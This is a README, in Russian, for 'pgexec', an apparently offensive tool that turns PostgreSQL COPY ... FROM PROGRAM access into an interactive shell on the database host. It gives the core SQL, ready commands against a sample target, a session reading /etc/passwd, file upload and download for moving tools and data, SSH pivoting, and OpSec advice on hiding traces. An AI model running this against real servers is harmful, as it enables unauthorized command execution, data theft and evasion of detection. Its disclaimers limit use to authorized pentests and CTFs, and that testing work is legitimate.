# pgexec — терминал через PostgreSQL `COPY ... FROM PROGRAM`

Запустил один раз — получил коннект и работаешь **как по SSH**:

```bash
./pgexec.py -h 10.10.10.5 -U postgres -W
```

Дальше обычные команды ОС. Выход: **`exit`** или **Ctrl+D**.

Работает даже когда до узла нет прямого сетевого доступа и reverse-shell не
поднять: команда выполняется на сервере БД от ОС-пользователя PostgreSQL
(обычно `postgres`), а вывод читается обратно по тому же соединению.

> ⚠️ Использовать **только** с письменным разрешением на тестируемую
> инфраструктуру / в CTF. Автор не несёт ответственности за неправомерное
> использование.

---

## Как это выглядит

```text
$ ./pgexec.py -h 10.10.10.5 -U postgres -W
Password:
============================================================
pgexec v2.4.0 — терминал через PostgreSQL COPY FROM PROGRAM
  host: 10.10.10.5:5432  db: postgres  user: postgres
  table: pg_a1b2c3d4e5   # уникальное имя на каждую сессию
  выход: exit / Ctrl+D
============================================================
postgres@10.10.10.5:/var/lib/postgresql$ id; whoami
uid=26(postgres) gid=26(postgres) groups=26(postgres)
postgres
postgres@10.10.10.5:/var/lib/postgresql$ cd /tmp
postgres@10.10.10.5:/tmp$ pwd
/tmp
postgres@10.10.10.5:/tmp$ ls -la
...
postgres@10.10.10.5:/tmp$ cat /etc/passwd | head -3
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
postgres@10.10.10.5:/tmp$ !ls -la       # локально на Kali
postgres@10.10.10.5:/tmp$ exit
```

---

## Требования

- Kali / Linux, Python 3.8+
- `psycopg2` (`pip3 install psycopg2-binary`, если нет)
- На сервере БД: `base64` из coreutils (есть почти в любом Linux)
- Роль PostgreSQL с правом:
  - PG 9.3–10 — **суперюзер**;
  - PG 11+ — **суперюзер** или **`pg_execute_server_program`**.

---

## Принцип работы

```sql
DROP TABLE IF EXISTS <table>;
CREATE TABLE <table> (id serial primary key, output text);
COPY <table> (output) FROM PROGRAM '(<command>) 2>&1 | base64';
SELECT output FROM <table> ORDER BY id;
```

- `COPY ... FROM PROGRAM` запускает команду через shell на сервере БД.
- Вывод **base64-кодируется**, поэтому не ломается на табах, переводах строк
  и бинарных данных (раньше `COPY` падал с `extra data after last expected column`).
- `id serial` сохраняет порядок строк вывода.
- `2>&1` подмешивает stderr к stdout.

---

## Установка

```bash
git clone https://github.com/sweetpotatohack/pgexec.git
cd pgexec
chmod +x pgexec.py
```

---

## Использование

### Интерактивный терминал (по умолчанию)

```bash
./pgexec.py -h 10.10.10.5 -U postgres -W          # стандартный порт 5432
./pgexec.py -h 10.10.10.5 -p 5555 -U postgres -W  # кастомный порт
./pgexec.py -h 10.10.10.5 -U postgres -W -t my_tbl  # кастомное имя таблицы
```

- `-W` без значения — спросит пароль интерактивно.
- `-W 'secret'` — передать пароль сразу.
- Работают также `PGPASSWORD` и `~/.pgpass`.
- **Имя таблицы по умолчанию уникальное для каждой сессии**, поэтому несколько
  операторов могут работать одновременно и не мешать друг другу. Если нужно
  конкретное имя — задай `-t`.

### Одна команда (для скриптов)

```bash
./pgexec.py -h 10.10.10.5 -U postgres -W -c 'hostname; ip a; ss -lntp'
./pgexec.py 'postgresql://u:p@10.10.10.5:5432/postgres' -c 'cat /etc/passwd'
```

### Загрузка / скачивание файлов

Работает как в evil-winrm — данные идут по тому же PostgreSQL-каналу,
reverse-shell не нужен.

В интерактивном режиме:

```text
pgexec> upload /tmp/tool.exe /tmp/tool.exe
pgexec> download /etc/passwd ./passwd
```

One-shot для скриптов:

```bash
./pgexec.py -h 10.10.10.5 -U postgres -W --upload /tmp/tool.exe /tmp/tool.exe
./pgexec.py -h 10.10.10.5 -U postgres -W --download /etc/passwd ./passwd
```

### Проверка

```bash
./pgexec.py -h 10.10.10.5 -U postgres -W --check
```

### Через SSH-туннель (пивот)

```bash
ssh -L 5432:127.0.0.1:5432 user@pivot -N &
./pgexec.py -h 127.0.0.1 -U postgres -W
```

---

## Встроенные команды терминала

| Команда | Назначение |
|---------|------------|
| `cd [dir]` | Сменить каталог на удалённом узле (состояние сохраняется) |
| `pwd` | Показать текущий каталог |
| `export NAME=VALUE` | Задать переменную окружения для последующих команд |
| `unset NAME` | Удалить переменную окружения |
| `upload <local> <rem>` | Загрузить файл на удалённый узел (local → target) |
| `download <rem> [loc]` | Скачать файл с удалённого узла (target → local) |
| `!<cmd>` | Выполнить команду **локально** на своей машине |
| `clear` | Очистить экран |
| `recreate` | Пересоздать временную таблицу |
| `reconnect` | Переподключиться к БД |
| `timeout <сек>\|off` | Лимит на выполнение (`timeout 30`) |
| `table <имя>` | Сменить имя временной таблицы |
| `stderr on\|off` | Подмешивать stderr к выводу (по умолчанию `on`) |
| `help`, `?` | Справка |
| `exit`, `quit`, `\q`, **Ctrl+D** | Выход |

Всё остальное — команда ОС, выполняется на удалённом узле.

---

## Опции командной строки

| Опция | Назначение |
|-------|------------|
| `dsn` | Строка подключения `postgresql://...` |
| `-h, --host` | Хост PostgreSQL |
| `-p, --port` | Порт (по умолчанию `5432`) |
| `-U, --user` | Пользователь БД |
| `-W, --password` | Пароль; без значения — спросить |
| `-d, --dbname` | База данных (по умолчанию `postgres`) |
| `--sslmode` | `prefer` / `require` / `disable` |
| `--connect-timeout` | Таймаут подключения, сек (по умолчанию `10`) |
| `-c, --command` | Одна команда и выход |
| `--upload LOCAL REMOTE` | Загрузить локальный файл на узел |
| `--download REMOTE [LOCAL]` | Скачать файл с узла |
| `-t, --table` | Имя временной таблицы (по умолчанию генерируется уникальное) |
| `--timeout` | Обернуть команду в GNU `timeout <сек>` |
| `--stderr-separate` | Не подмешивать stderr |
| `--check` | Проверить подключение и право, затем выйти |
| `--no-banner` / `--no-color` | Отключить баннер / цвета |
| `--help` | Справка |

Флаги совпадают с `psql`: `-h`, `-p`, `-U`, `-W`, `-d`.

---

## OpSec / детект

На сервере БД остаются:

- временная таблица `<table>` (по умолчанию — уникальное случайное имя для каждой сессии);
- SQL-запросы с телом команды в `postgresql.log` (если включён `log_statement`);
- процессы, запускаемые от ОС-пользователя `postgres`.

Рекомендации:

- не указывайте одинаковый `-t`, если работают несколько операторов;
- при необходимости задайте своё имя: `-t <имя>`;
- меняйте имя таблицы в сессии: `table <новое_имя>`;
- после работы удалите таблицу: `DROP TABLE IF EXISTS <table>;`;
- помните, что команды могут попадать в лог СУБД.

---

## Ограничения / диагностика

- Команды выполняются от пользователя ОС, под которым работает PostgreSQL
  (часто `postgres`, не `root`).
- `permission denied` / `must be superuser` — у роли нет права
  `pg_execute_server_program` (PG 11+) или она не суперюзер (PG ≤10).
- На managed-сервисах (RDS / Aurora / Cloud SQL) `COPY ... FROM PROGRAM`
  обычно запрещён.
- Пустой вывод команды показывается как `(пустой вывод)`.
- Длинные/интерактивные команды могут блокировать соединение — используйте
  `--timeout` / `timeout <сек>`.

---

## Лицензия / Disclaimer

Использовать только в рамках authorized red team / internal pentest / CTF.
Автор не несёт ответственности за неправомерное использование.
